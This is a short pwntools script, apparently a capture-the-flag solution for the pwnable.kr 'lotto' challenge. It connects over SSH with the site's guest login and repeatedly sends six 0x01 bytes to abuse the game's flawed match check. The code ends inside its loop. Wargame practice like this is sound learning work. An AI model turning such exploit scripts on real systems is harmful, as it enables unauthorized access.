from pwn import *

context.log_level = 'debug'

conn = ssh(host = "pwnable.kr", port = 2222, user = "lotto", password = "guest")
p = conn.process('./lotto')
print("process started")

while True:
    print(p.recvuntil(b"3. Exit"))
    p.sendline(b"1")
    
    p.send(b"\x01"*6)
    p.recvuntil(b"bad luck..")
  